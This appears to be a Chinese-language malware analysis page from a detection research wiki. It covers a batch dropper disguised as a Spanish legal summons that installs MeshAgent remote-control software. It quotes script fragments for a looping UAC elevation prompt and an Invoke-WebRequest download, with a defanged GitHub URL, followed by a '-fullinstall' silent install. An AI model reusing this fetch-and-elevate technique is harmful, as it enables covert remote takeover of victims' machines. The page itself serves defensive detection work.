---
title: "Windows 2026-11 MeshAgent（第 7 类武器化 RMM）西语司法传票 Aviso_Prejuridico.bat（死循环 UAC 强逼提权 + GitHub 直拉实样）"
type: sample-analysis
track: 高危权限诱导
platform: Windows
family: "MeshAgent-RMM-Abuse"
sha256: 07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558
first_seen: "2026-11-04"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\07e26317533211e8\\07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.bat"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.zip"
parent_page: "wiki/[高危权限诱导] Permission Inducement/[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控.md"
attack_surface: ["windows-batch-dropper", "rmm-client-install"]
coercion_mechanisms: ["fake-legal-summons", "uac-prompt-fatigue"]
evasion_techniques: ["github-raw-hosting", "hidden-powershell-staging"]
solvable_layers: ["HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[高危权限诱导] Permission Inducement/[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控.md"
deception_subtype: commercial_rmm_abuse
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Windows 2026-11 MeshAgent（第 7 类武器化 RMM）西语司法传票 Aviso_Prejuridico.bat（死循环 UAC 强逼提权 + GitHub 直拉实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558` |
| **归档 SHA-256（MalwareBazaar）** | `07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558` |
| **原始文件名 / 类型** | `Aviso_Prejuridico_938735688726911219401174197697440752879.bat` / `bat`（`1,140` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `MeshAgent-RMM-Abuse` |
| **首次捕获日期 / 情报标签** | `2026-11-04` / `bat, MeshAgent` |
| **本地解包实样路径** | [07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.bat](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/07e26317533211e8/07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.bat) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\07e26317533211e8\07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.bat`) |
| **本地原始加密归档路径** | [07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.zip`) |
| **挂载父页面** | [[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]] |

## 2. 实样深度逆向摘要

2026-11-04 实时捕获的 **全库第 7 类被武器化商业/开源 RMM 工具——`MeshAgent`（MeshCentral）** 实样 `Aviso_Prejuridico_9387...bat`（西语“诉前司法通知”，1,140 字节）。该脚本最突出的交互强制特征是内置 **无限死循环 UAC 提权轰炸**（`:try_elevate` 调用 `Start-Process ... -Verb RunAs` 后判断 `if %errorlevel% neq 0 goto :try_elevate`，只要用户点击“否”就立刻重弹直至妥协），一旦提权成功即直接从白域 **GitHub Raw（`roxanachacon1980/archibaldos/.../meshagent64-Clients[.]exe`）** 拉取预配置远控并静默执行 **`-fullinstall`** 注册系统级远程桌面服务。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`bat` / `1,140` 字节
- **关键脚本/指令命中**：`powershell`
- **提取网络指标（已去活）**：`hxxps://github[.]com/roxanachacon1980/archibaldos/raw/refs/heads/main/meshagent64-Clients[.]exe`
- 无限死循环 UAC 疲劳逼迫：`powershell ... -Verb RunAs -Wait; exit 0 } catch { exit 1 }` 配合 `if %errorlevel% neq 0 goto :try_elevate`，典型权限诱导疲劳攻击（Prompt Fatigue）。
- 白域 GitHub 托管开源 RMM：`Invoke-WebRequest -Uri 'hxxps://github[.]com/roxanachacon1980/archibaldos/raw/refs/heads/main/meshagent64-Clients[.]exe'` 并以 `-fullinstall` 静默注册持久远控服务。

## 4. 真实诱导与攻击链还原

以西语“诉前司法通知”邮件恐吓诱导双击 `.bat` -> 释放 `%TEMP%\mesh_work.ps1` 并循环轰炸 UAC 弹窗逼迫用户点击“是” -> 从 GitHub 拉取攻击者预配置 `MeshAgent` -> `-fullinstall` 获 SYSTEM 级持久远程接管。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 对 `.bat` 内“死循环 `-Verb RunAs` + 下载外部可执行文件 + `-fullinstall`”模式直接定黑；`HSDR` 在同一脚本连续触发 UAC 提权重试及拉取开源 RMM 时强制熔断。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`commercial_rmm_abuse`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 脚本为纯明文批处理，内部无任何用户可见诱骗文案，司法传票诱饵只承载于文件名与投递邮件层，SG 语义层无输入。
- **落盘二进制精确校验**：`SHA-256 = 07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/07e26317533211e8/07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.bat)

**实证复核摘要**：批处理全文可读，行为链完整：GitHub raw 直拉 MeshAgent 客户端并 -fullinstall 部署，外层以西班牙语司法传票命名，内层以 UAC 拒绝重试死循环施压提权。静态深度为全文级，但脚本内无诱骗文案，社交工程仅存于文件名—内容二分。

**本地磁盘实测证据锚点**：
- 脚本将 PowerShell 逻辑写入 %TEMP%\mesh_work.ps1，用 Invoke-WebRequest 从 hxxps://github[.]com/roxanachacon1980/archibaldos/raw/refs/heads/main/meshagent64-Clients[.]exe 直拉实样，并以 -fullinstall 参数启动静默安装。
- 以 net session 探测管理员权限，失败即以 -Verb RunAs 隐藏窗口重试并 `goto :try_elevate` 回跳，构成 UAC 拒绝—重试疲劳循环，成功后直接隐藏执行临时脚本。
<!-- CLAUDE_AUDIT_END -->
